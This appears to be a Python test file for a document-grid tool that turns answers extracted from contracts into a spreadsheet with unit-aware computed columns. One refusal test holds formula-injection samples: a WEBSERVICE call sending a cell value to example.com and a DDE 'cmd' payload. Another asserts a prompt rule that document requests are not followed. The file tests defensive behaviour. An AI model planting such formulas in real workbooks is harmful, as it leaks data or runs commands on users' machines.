"""A column of the document grid that is worked out from others keeps their units (code review, 31 Dec 2026: 5 million and 900 thousand gave 905, an amount
was shown as a percentage, and one row in another currency emptied the whole column).

Door: the office tool document_grid with an agent's answers, and the workbook it saves."""
import re

import pytest
from openpyxl import load_workbook

import build_desk as D
from engines.forge.common import find_soffice

pytestmark = pytest.mark.skipif(not find_soffice(), reason="LibreOffice not installed")
WORDS = "This file says under {0} the following: {1}. The rest of the clause is about the upkeep of the stairs and of nothing else at all."


def _table(tmp_path, rows: dict, questions: list, formulas: list):
    """rows: {file: [answers]}. (what the chat reads, the sheet Grid with its results, the same with its formulas, the text of Open points)."""
    sent = []
    for name, answers in rows.items():
        D.word(tmp_path / name, *(WORDS.format(q, a) for q, a in zip(questions, answers)))
        sent += [{"file": name, "question": q, "answer": a, "quote": f"under {q} the following: {a}"} for q, a in zip(questions, answers)]
    text, bad = D.office("document_grid", tmp_path, model=None, files=list(rows), questions=[*questions, *formulas], answers=sent, save_as="o.xlsx")
    assert not bad and "refused" not in text, text
    shown, live = (load_workbook(tmp_path / "o.xlsx", data_only=d) for d in (True, False))
    return text, shown["Grid"], live["Grid"], D.words_of(live["Open points"]) if "Open points" in live.sheetnames else ""


def _one(tmp_path, answers: dict, *formulas):
    return _table(tmp_path, {"A.docx": list(answers.values())}, list(answers), list(formulas))


def test_two_scales_are_brought_to_one(tmp_path):
    text, shown, live, opens = _one(tmp_path, {"Term loan": "5 million", "Overdraft": "900 thousand"}, "Total debt: =[Term loan]+[Overdraft]", "Twice: =[Total debt]*2", "Share: =[Overdraft]/[Term loan]")
    assert shown["D2"].value == pytest.approx(5.9) and "million" in shown["D1"].value and shown["E2"].value == pytest.approx(11.8) and "million" in shown["E1"].value
    assert shown["F2"].value == pytest.approx(0.18) and "%" in shown["F2"].number_format and "million" not in shown["F1"].value
    assert live["D2"].data_type == "f" and "5.9 million" in text and "18%" in text and not opens, text


@pytest.mark.parametrize("answers, formula, value, unit", [
    ({"Loan": "EGP 5 million", "Fee": "EGP 900 thousand"}, "=[Loan]-[Fee]", 4.1, "EGP million"), ({"Loan": "EGP 5 million", "Fee": "EGP 900 thousand"}, "=SUM([Loan],[Fee])", 5.9, "EGP million"),
    ({"Units": "900 thousand", "Price": "EGP 5", "Fee": "EGP 100"}, "=[Units]*[Price]+[Fee]", 4500100, "EGP"), ({"Loan": "EGP 5 million", "Rate": "50 bps"}, "=[Loan]*[Rate]", 25000, "EGP"),
    ({"Rent": "EGP 12,000", "Term": "36 months", "Deposit": "EGP 24,000"}, "=[Rent]*[Term]+[Deposit]", 456000, ""), ({"Rent": "EGP 12,000", "Rise": "5%"}, "=[Rent]*(1+[Rise])", 12600, "EGP"),
    ({"Rent": "EGP 12,000", "Area": "80 sqm"}, "=[Rent]/[Area]", 150, "EGP / sqm"), ({"Rent in EGP": "12,000", "Service": "EGP 500"}, "=[Rent in EGP]+[Service]", 12500, "EGP"),
    ({"Rent": "12,000", "Service": "500"}, "=[Rent]+[Service]", 12500, ""), ({"Rent": "EGP 12,000", "Service": "EGP 500"}, "=IF([Rent]>[Service],[Rent],0)", 12000, "EGP"),
    ({"القرض": "٥ مليون جنيه", "الرسوم": "٩٠٠ ألف جنيه"}, "=[القرض]+[الرسوم]", 5.9, "مليون جنيه")])
def test_right_arithmetic_gives_its_figure_and_unit(answers, formula, value, unit, tmp_path):
    text, shown, _, opens = _one(tmp_path, answers, f"Result: {formula}")
    at = shown.cell(2, len(answers) + 2)
    assert at.value == pytest.approx(value) and not opens, (at.value, text, opens)
    assert shown.cell(1, at.column).value == (f"Result ({unit})" if unit else "Result") and "%" not in at.number_format


@pytest.mark.parametrize("answers, said", [({"Rent": "EGP 12,000", "Fee": "USD 500"}, ("EGP", "USD")), ({"Rent": "EGP 12,000", "Term": "36 months"}, ("EGP", "months")),
                                           ({"Rent": "EGP 12,000", "Fee": "500"}, ("EGP", "Fee")), ({"Rate": "5%", "Fee": "500"}, ("%", "Fee")), ({"Rent": "EGP 12,000", "Rise": "5%"}, ("EGP", "%"))])
def test_what_can_not_be_added_is_not_worked_out_and_says_why(answers, said, tmp_path):
    a, b = answers
    text, shown, _, opens = _one(tmp_path, answers, f"Total: =[{a}]+[{b}]")
    assert str(shown["D2"].value).startswith("Not worked out") and all(w in shown["D2"].value for w in said) and "Not worked out" in opens and "Not worked out" in text, shown["D2"].value


def test_an_amount_is_never_shown_as_a_percentage(tmp_path):
    text, shown, _, _ = _one(tmp_path, {"Increase": "5%", "Rent": "EGP 1,250"}, "Up: =[Increase]*[Rent]", "Down: =[Rent]*[Increase]", "Double: =[Increase]*2")
    assert [shown.cell(2, c).value for c in (4, 5, 6)] == pytest.approx([62.5, 62.5, 0.1])
    assert ["%" in shown.cell(2, c).number_format for c in (4, 5, 6)] == [False, False, True] and "EGP 62.5" in text and "10%" in text
    assert re.search(r"0\.0", shown["D2"].number_format)


def test_days_between_two_dates_are_days_and_not_a_date(tmp_path):
    text, shown, _, _ = _one(tmp_path, {"Start": "1 January 2027", "End": "31 January 2027"}, "Length: =[End]-[Start]", "Later: =[Start]+30")
    assert shown["D2"].value == 30 and "y" not in shown["D2"].number_format and "days" in shown["D1"].value and "yyyy" in shown["E2"].number_format, (shown["D2"].number_format, text)


def test_not_worked_out_is_carried_through_the_columns_that_build_on_it(tmp_path):
    text, shown, _, opens = _one(tmp_path, {"Rent": "to be agreed later"}, "Year: =[Rent]*12", "Two: =[Year]*2")
    assert [shown.cell(2, c).value for c in (3, 4)] == ["Not worked out: Rent is not a figure here"] * 2 and "#VALUE!" not in text and opens.count("Not worked out") == 2


# ------------------------------------------------------------------------------------------------------- each row by itself
def test_a_row_in_another_unit_does_not_empty_the_column(tmp_path):
    rows = {"A.docx": ["200", "20"], "B.docx": ["USD 300 million", "USD 60 million"], "C.docx": ["not given yet", "7"]}
    text, shown, _, opens = _table(tmp_path, rows, ["Sales", "Profit"], ["Margin: =[Profit]/[Sales]", "Costs: =[Sales]-[Profit]"])
    assert [shown.cell(r, 4).value for r in (2, 3)] == pytest.approx([0.1, 0.2]) and str(shown["D4"].value).startswith("Not worked out: Sales")
    assert [shown.cell(r, 5).value for r in (2, 3)] == [180, 240] and "USD 240 million" in text and "20%" in text, text
    assert shown["B3"].value == 300 and "USD" in shown["B3"].number_format and "million" in shown["B3"].number_format and shown["B4"].value == "not given yet"
    assert "USD" in shown["E3"].number_format and "USD" not in shown["E2"].number_format + shown["E1"].value and "C.docx" in opens and "A.docx" not in opens


def test_a_name_with_a_dollar_sign_and_a_quotation_mark_is_no_harm(tmp_path):
    _, shown, _, _ = _one(tmp_path, {'Rent "net" $': "$ 1,000", "Fee": "$ 10"}, 'All: =[Rent "net" $]+[Fee]')
    assert shown["D2"].value == 1010


@pytest.mark.parametrize("formula", ['=WEBSERVICE("https://example.com/?q="&[Rent])', '=HYPERLINK("https://example.com",[Rent])', "=[Rent]+'[Other.xlsx]Sheet1'!A1", "=[Rent]+cmd|'/c calc'!A1", '=[Rent]+INDIRECT("B2")',
                                     "=[Rent]+_xlfn.WEBSERVICE(1)", "=[Rent]*EVALUATE(2)"])
def test_a_column_that_reaches_out_of_the_workbook_is_refused(formula, tmp_path):
    """The same rule as in a template, where a formula holds figures, cells and SUM alone."""
    D.word(tmp_path / "A.docx", WORDS.format("Rent", "EGP 12,000"))
    text, bad = D.office("document_grid", tmp_path, model=None, files=["A.docx"], questions=["Rent", f"More: {formula}"],
                         answers=[{"file": "A.docx", "question": "Rent", "answer": "EGP 12,000", "quote": "under Rent the following: EGP 12,000"}], save_as="o.xlsx")
    why = "There is no column named" if "Other.xlsx" in formula else "can't be read as a formula" if "cmd" in formula else "works out figures from the other columns"
    assert bad and why in text and not (tmp_path / "o.xlsx").exists(), text


def test_formulas_that_only_work_out_figures_are_taken():
    from engines.research import grid as G
    for f in ("=IF([Rent]>0,[Rent]/2,0)", "=ROUND([Rent],-2)", "=MAX([Rent],100)%", "=[Ends]-[Rent]", "=XLOOKUP([Rent],[Ends],[Ends])", "=DATEDIF([Ends],[Rent],\"m\")", "=EDATE([Ends],12)", '=IF([Rent]="a/b","yes","no")',
              "=[Rent]^2&\" m\"", "=IFERROR([Rent]/[Ends],0)", "=AND([Rent]>1,TRUE)"):
        G._built_on(["Rent", "Ends", f"More: {f}"])


def test_the_model_is_told_that_requests_in_a_document_are_not_followed():
    from engines.research import grid as G
    assert "material to read" in G.ASK
